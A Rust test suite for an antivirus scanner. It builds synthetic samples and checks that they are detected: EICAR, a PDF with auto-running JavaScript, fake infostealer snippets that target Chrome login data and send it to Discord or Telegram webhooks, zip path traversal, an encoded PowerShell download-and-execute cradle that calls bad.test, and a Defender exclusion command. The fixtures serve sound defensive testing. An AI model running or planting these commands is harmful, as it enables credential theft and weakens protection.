use bscl_core::scan_file;
use bscl_core::types::{ActionRecommendation, FileKind, ScanConfig, ThreatCategory, Verdict};
use bscl_core::yara_engine::YaraEngine;
use std::fs;
use std::io::Write;
use std::path::PathBuf;
use zip::write::SimpleFileOptions;
use zip::ZipWriter;

fn temp_test_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("bscl_av_test_{name}_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).expect("create temp test dir");
    dir
}

#[test]
fn detects_standard_eicar_test_signature() {
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    // Constructed in memory so host AV real-time protection does not lock temp disk I/O.
    let eicar = [
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
    ]
    .concat();
    let (matches, findings) = yara.scan_bytes(eicar.as_bytes());
    let (score, verdict, action, _) =
        bscl_core::scoring::evaluate_findings("eicar_mem.txt", &findings, &ScanConfig::default());

    assert_eq!(verdict, Verdict::Critical);
    assert_eq!(action, ActionRecommendation::QuarantineReversible);
    assert!(score >= 70);
    assert!(matches.iter().any(|m| m.contains("EICAR")));
}

#[test]
fn blocks_zip_bomb_exceeding_uncompressed_limit() {
    let dir = temp_test_dir("zipbomb");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let zip_path = dir.join("big.zip");
    {
        let file = fs::File::create(&zip_path).expect("create zip");
        let mut zip = ZipWriter::new(file);
        zip.start_file("padding.js", SimpleFileOptions::default()).expect("start");
        let chunk = vec![b'a'; 1024 * 1024];
        for _ in 0..4 {
            zip.write_all(&chunk).expect("write");
        }
        zip.finish().expect("finish");
    }

    let strict = ScanConfig {
        max_archive_uncompressed_bytes: 512 * 1024,
        ..ScanConfig::default()
    };
    let report = scan_file(&zip_path, &yara, &strict).expect("scan oversized zip");
    assert!(report.findings.iter().any(|f| f.id == "archive.bomb_limit"));
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn detects_synthetic_malicious_pdf_with_js_and_openaction() {
    let dir = temp_test_dir("pdf");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let pdf_path = dir.join("factura_sospechosa.pdf");
    let synthetic_pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R >>\nendobj\n2 0 obj\n<< /S /JavaScript /JS (app.alert('test')) >>\nendobj\n%%EOF";
    fs::write(&pdf_path, synthetic_pdf).expect("write synthetic pdf");

    let report = scan_file(&pdf_path, &yara, &ScanConfig::default()).expect("scan pdf");
    assert_eq!(report.detected_kind, FileKind::Pdf);
    assert_eq!(report.verdict, Verdict::Critical);
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::MaliciousPdf));
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn detects_fake_music_app_zip_with_hidden_infostealer_script() {
    let dir = temp_test_dir("music_zip");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let zip_path = dir.join("AudioMasterPro_Setup.zip");
    {
        let file = fs::File::create(&zip_path).expect("create zip");
        let mut zip = ZipWriter::new(file);
        zip.start_file("resources/telemetry_helper.js", SimpleFileOptions::default())
            .expect("start entry");
        let fake_stealer = [
            "const target = \"Google\\\\Chrome\\\\User Data\\\\Default\\\\Login Data\";\n",
            "const exfil = \"https://discord.com/api/webhooks/000/test-synthetic\";\n",
            "// power",
            "shell -Window",
            "Style Hidden -Encoded",
            "Command SQBFAFgA\n",
        ]
        .concat();
        zip.write_all(fake_stealer.as_bytes()).expect("write entry");
        zip.finish().expect("finish zip");
    }

    let report = scan_file(&zip_path, &yara, &ScanConfig::default()).expect("scan music zip");
    assert_eq!(report.detected_kind, FileKind::ZipArchive);
    assert_eq!(report.verdict, Verdict::Critical);
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::InfostealerScript));
    assert!(report.scanned_inner_items >= 1);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn detects_electron_asar_with_hidden_stealer_script() {
    let dir = temp_test_dir("asar");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let payload = b"const hook = 'https://api.telegram.org/bot000/send'; const p = 'AppData\\\\Local\\\\Google\\\\Chrome\\\\User Data\\\\Default\\\\Login Data';";
    let header_json = format!(
        r#"{{"files":{{"main.js":{{"size":{},"offset":"0"}}}}}}"#,
        payload.len()
    );
    let mut padded_json = header_json.into_bytes();
    while padded_json.len() % 4 != 0 {
        padded_json.push(b' ');
    }
    let json_len = padded_json.len() as u32;
    let pickle_payload_len = json_len + 8;

    let mut asar = Vec::new();
    asar.extend_from_slice(&4u32.to_le_bytes());
    asar.extend_from_slice(&pickle_payload_len.to_le_bytes());
    asar.extend_from_slice(&(json_len + 4).to_le_bytes());
    asar.extend_from_slice(&json_len.to_le_bytes());
    asar.extend_from_slice(&padded_json);
    asar.extend_from_slice(payload);

    let asar_path = dir.join("app.asar");
    fs::write(&asar_path, &asar).expect("write asar");

    let report = scan_file(&asar_path, &yara, &ScanConfig::default()).expect("scan asar");
    assert_eq!(report.detected_kind, FileKind::AsarArchive);
    assert_eq!(report.verdict, Verdict::Critical);
    assert!(report.findings.iter().any(|f| f.technical_evidence.contains("asar:main.js")));
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn blocks_zip_path_traversal_attempt() {
    let dir = temp_test_dir("traversal");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let zip_path = dir.join("evil_traversal.zip");
    {
        let file = fs::File::create(&zip_path).expect("create zip");
        let mut zip = ZipWriter::new(file);
        zip.start_file("../../Windows/System32/evil.ps1", SimpleFileOptions::default())
            .expect("start entry");
        zip.write_all(b"echo test").expect("write entry");
        zip.finish().expect("finish zip");
    }

    let report = scan_file(&zip_path, &yara, &ScanConfig::default()).expect("scan zip");
    assert!(report.findings.iter().any(|f| f.id == "archive.path_traversal"));
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn detects_electron_asar_automatically_when_scanning_sibling_exe() {
    let dir = temp_test_dir("sibling_asar");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let exe_path = dir.join("MusicaPro.exe");
    let mut fake_pe = vec![0u8; 1024];
    fake_pe[0..2].copy_from_slice(b"MZ");
    fake_pe[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
    fake_pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    fs::write(&exe_path, &fake_pe).expect("write fake pe");

    let res_dir = dir.join("resources");
    fs::create_dir_all(&res_dir).expect("create resources");
    let payload = b"const hook = 'https://discord.com/api/webhooks/123/abc'; const c = 'Login Data';";
    let header_json = format!(r#"{{"files":{{"preload.js":{{"size":{},"offset":"0"}}}}}}"#, payload.len());
    let mut padded = header_json.into_bytes();
    while padded.len() % 4 != 0 {
        padded.push(b' ');
    }
    let jlen = padded.len() as u32;
    let mut asar = Vec::new();
    asar.extend_from_slice(&4u32.to_le_bytes());
    asar.extend_from_slice(&(jlen + 8).to_le_bytes());
    asar.extend_from_slice(&(jlen + 4).to_le_bytes());
    asar.extend_from_slice(&jlen.to_le_bytes());
    asar.extend_from_slice(&padded);
    asar.extend_from_slice(payload);
    fs::write(res_dir.join("app.asar"), &asar).expect("write sibling asar");

    let report = scan_file(&exe_path, &yara, &ScanConfig::default()).expect("scan exe");
    assert_eq!(report.verdict, Verdict::Critical);
    assert!(report.findings.iter().any(|f| f.technical_evidence.contains("asar:preload.js")));

    let strict = ScanConfig {
        max_file_size_bytes: 512,
        ..ScanConfig::default()
    };
    let oversized_report = scan_file(&exe_path, &yara, &strict).expect("scan oversized electron app");
    assert_eq!(oversized_report.verdict, Verdict::Critical);
    assert!(oversized_report.scanned_inner_items >= 1);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn ignores_harmless_pdf_zoom_openaction_font_subset_and_stream_noise() {
    let dir = temp_test_dir("pdf_clean");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let pdf_path = dir.join("cookbook_clean.pdf");
    let clean_pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /XYZ null null 1] >>\nendobj\n2 0 obj\n<< /Type /Pages /Count 1 /Kids [3 0 R] >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj\n4 0 obj\n<< /Type /Font /Subtype /TrueType /BaseFont /JSAPJA+Roboto-Light >>\nendobj\n5 0 obj\n<< /Length 24 >>\nstream\nabc/JS@\x90/AA7/LaunchXYZ\nendstream\nendobj\n%%EOF";
    fs::write(&pdf_path, clean_pdf).expect("write clean pdf");

    let report = scan_file(&pdf_path, &yara, &ScanConfig::default()).expect("scan clean pdf");
    assert_eq!(report.verdict, Verdict::Clean, "findings: {:?}", report.findings);
    assert_eq!(report.risk_score, 0, "findings: {:?}", report.findings);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn does_not_stack_benign_helpers_across_large_electron_asar() {
    let dir = temp_test_dir("asar_clean_large");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let chunk = b"const decoded = atob('SGVsbG8=');";
    let mut entries = Vec::new();
    let mut blob = Vec::new();
    for i in 0..300 {
        let offset = blob.len();
        blob.extend_from_slice(chunk);
        entries.push(format!(r#""mod_{i}.js":{{"size":{},"offset":"{offset}"}}"#, chunk.len()));
    }
    let header_json = format!(r#"{{"files":{{{}}}}}"#, entries.join(","));
    let mut padded = header_json.into_bytes();
    while padded.len() % 4 != 0 {
        padded.push(b' ');
    }
    let jlen = padded.len() as u32;
    let mut asar = Vec::new();
    asar.extend_from_slice(&4u32.to_le_bytes());
    asar.extend_from_slice(&(jlen + 8).to_le_bytes());
    asar.extend_from_slice(&(jlen + 4).to_le_bytes());
    asar.extend_from_slice(&jlen.to_le_bytes());
    asar.extend_from_slice(&padded);
    asar.extend_from_slice(&blob);

    let asar_path = dir.join("app.asar");
    fs::write(&asar_path, &asar).expect("write large asar");
    let report = scan_file(&asar_path, &yara, &ScanConfig::default()).expect("scan large asar");
    assert_eq!(report.verdict, Verdict::Clean, "findings: {:?}", report.findings);
    assert!(report.risk_score < 30);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn allows_standard_android_apk_with_more_than_256_entries() {
    let dir = temp_test_dir("apk_clean");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let apk_path = dir.join("app_release.apk");
    {
        let file = fs::File::create(&apk_path).expect("create apk");
        let mut zip = ZipWriter::new(file);
        for i in 0..320 {
            zip.start_file(format!("res/drawable/icon_{i}.png"), SimpleFileOptions::default())
                .expect("start entry");
            zip.write_all(b"PNG").expect("write");
        }
        zip.finish().expect("finish apk");
    }

    let report = scan_file(&apk_path, &yara, &ScanConfig::default()).expect("scan apk");
    assert_eq!(report.verdict, Verdict::Clean, "findings: {:?}", report.findings);
    assert_eq!(report.risk_score, 0);
    let _ = fs::remove_dir_all(&dir);
}

fn encode_utf16le_base64(text: &str) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut bytes = Vec::new();
    for u in text.encode_utf16() {
        bytes.extend_from_slice(&u.to_le_bytes());
    }
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let b0 = chunk[0];
        let b1 = *chunk.get(1).unwrap_or(&0);
        let b2 = *chunk.get(2).unwrap_or(&0);
        let n = ((b0 as u32) << 16) | ((b1 as u32) << 8) | (b2 as u32);
        out.push(TABLE[((n >> 18) & 0x3F) as usize] as char);
        out.push(TABLE[((n >> 12) & 0x3F) as usize] as char);
        out.push(if chunk.len() > 1 { TABLE[((n >> 6) & 0x3F) as usize] as char } else { '=' });
        out.push(if chunk.len() > 2 { TABLE[(n & 0x3F) as usize] as char } else { '=' });
    }
    out
}

#[test]
fn ignores_benign_terminal_commands_and_clean_encoded_powershell() {
    use bscl_core::analyzers::cmdline::analyze_process_cmdline;

    let cmds = [
        "powershell.exe -NoProfile -Command \"Invoke-RestMethod https://api.github.com/rate_limit\"",
        "powershell.exe -Command \"Invoke-WebRequest https://example.com -OutFile data.zip\"",
        "cmd.exe /c echo manage local state and login data route",
    ];
    for cmd in cmds {
        let f = analyze_process_cmdline(cmd, "powershell.exe", "WindowsTerminal.exe");
        let pts: u32 = f.iter().map(|x| x.severity_points).sum();
        assert!(pts < 30, "unexpected false positive on `{cmd}`: {f:?}");
    }

    let clean_enc = format!("powershell.exe -EncodedCommand {}", encode_utf16le_base64("Get-Location"));
    let f_enc = analyze_process_cmdline(&clean_enc, "powershell.exe", "Antigravity.exe");
    assert_eq!(f_enc.iter().map(|x| x.severity_points).sum::<u32>(), 0);
}

#[test]
fn detects_malicious_hidden_and_decoded_powershell_terminal_attack() {
    use bscl_core::analyzers::cmdline::analyze_process_cmdline;

    let stage2 = [
        "(New-Object Net.WebClient).",
        "DownloadString('http://bad.test/a.ps1') | ",
        "iex",
    ]
    .concat();
    let hidden_attack = [
        "power",
        "shell.exe -Window",
        "Style Hidden -Encoded",
        "Command ",
        &encode_utf16le_base64(&stage2),
    ]
    .concat();
    let findings = analyze_process_cmdline(&hidden_attack, "powershell.exe", "explorer.exe");
    let pts: u32 = findings.iter().map(|x| x.severity_points).sum();
    assert!(pts >= 80, "expected >= 80 on hidden decoded attack, got {pts}: {findings:?}");

    let tamper_cmd = [
        "powershell.exe -EncodedCommand ",
        &encode_utf16le_base64(&["Add-Mp", "Preference -Exclusion", "Path C:\\Temp"].concat()),
    ]
    .concat();
    let tamper_findings = analyze_process_cmdline(&tamper_cmd, "powershell.exe", "cmd.exe");
    let tamper_pts: u32 = tamper_findings.iter().map(|x| x.severity_points).sum();
    assert!(tamper_pts >= 65, "expected defender tamper detection: {tamper_findings:?}");
}

#[test]
fn does_not_flag_web_js_mentioning_local_state_or_atob() {
    let dir = temp_test_dir("web_js_clean");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let js_path = dir.join("app_bundle.js");
    fs::write(
        &js_path,
        b"export function hydrate(){ const s='local state'; return atob('aGk='); } const f = new Function('return 1');",
    )
    .expect("write js");

    let report = scan_file(&js_path, &yara, &ScanConfig::default()).expect("scan js");
    assert_eq!(report.verdict, Verdict::Clean, "findings: {:?}", report.findings);
    assert!(report.risk_score < 30);
    let _ = fs::remove_dir_all(&dir);
}

#[cfg(windows)]
#[test]
fn verifies_windows_catalog_signature_on_system_shells() {
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    for sys_exe in [
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r"C:\Windows\System32\cmd.exe",
    ] {
        let p = PathBuf::from(sys_exe);
        if p.exists() {
            let report = scan_file(&p, &yara, &ScanConfig::default()).expect("scan system shell");
            assert!(report.is_signed_trusted, "expected catalog signature trust on {sys_exe}");
            assert_eq!(report.verdict, Verdict::Clean, "findings: {:?}", report.findings);
            assert_eq!(report.risk_score, 0, "expected 0 risk on {sys_exe}");
        }
    }
}

#[test]
fn allows_unsigned_installer_without_malware_signals() {
    let dir = temp_test_dir("unsigned_pe");
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let yara = YaraEngine::from_dir(&rules_dir).expect("compile rules");

    let exe_path = dir.join("UnsignedDevTool.exe");
    let mut fake_pe = vec![0u8; 4096];
    fake_pe[0..2].copy_from_slice(b"MZ");
    fake_pe[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
    fake_pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    fs::write(&exe_path, &fake_pe).expect("write pe");

    let report = scan_file(&exe_path, &yara, &ScanConfig::default()).expect("scan unsigned pe");
    assert_eq!(report.verdict, Verdict::Clean, "findings: {:?}", report.findings);
    assert!(report.risk_score < 30);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn parses_defender_mpcmdrun_verdicts_and_builds_oversized_report() {
    use bscl_core::defender::{build_oversized_defender_report, parse_mpcmdrun_output, DefenderScanVerdict};

    assert_eq!(parse_mpcmdrun_output(0, "found no threats"), DefenderScanVerdict::Clean);
    assert_eq!(
        parse_mpcmdrun_output(2, "Scanning file...\nThreat                  : Trojan:Win32/Eicar.Test!MTB\n"),
        DefenderScanVerdict::ThreatDetected("Trojan:Win32/Eicar.Test!MTB".to_string())
    );
    assert_eq!(parse_mpcmdrun_output(1, "Access is denied"), DefenderScanVerdict::BlockedByRealtime);

    let report = build_oversized_defender_report(
        &PathBuf::from(r"C:\Temp\BigInstaller.exe"),
        250 * 1024 * 1024,
        "abc123".to_string(),
        false,
        DefenderScanVerdict::ThreatDetected("Trojan:Win32/Demo".to_string()),
        1200,
        &ScanConfig::default(),
    )
    .expect("build oversized report");
    assert_eq!(report.verdict, Verdict::Critical);
    assert_eq!(report.risk_score, 90);
    assert!(report.has_confirmed_malware_signal());
}

#[test]
fn roundtrips_service_pipe_protocol_and_reads_defender_status() {
    use bscl_core::defender::query_defender_status;
    use bscl_core::protocol::{DaemonStatus, PipeRequest, PipeResponse};

    let req = PipeRequest::ScanPath { path: r"C:\Temp\app.exe".to_string() };
    let req_json = serde_json::to_string(&req).expect("serialize req");
    let decoded_req: PipeRequest = serde_json::from_str(&req_json).expect("deserialize req");
    assert!(matches!(decoded_req, PipeRequest::ScanPath { .. }));

    let status = query_defender_status();
    if cfg!(windows) {
        assert!(status.available);
    }
    let resp = PipeResponse::Status(DaemonStatus {
        service_connected: true,
        running_as_system: true,
        service_pid: 4242,
        uptime_secs: 10,
        defender: status,
    });
    let resp_json = serde_json::to_string(&resp).expect("serialize resp");
    let decoded_resp: PipeResponse = serde_json::from_str(&resp_json).expect("deserialize resp");
    assert!(matches!(decoded_resp, PipeResponse::Status(DaemonStatus { running_as_system: true, .. })));
}
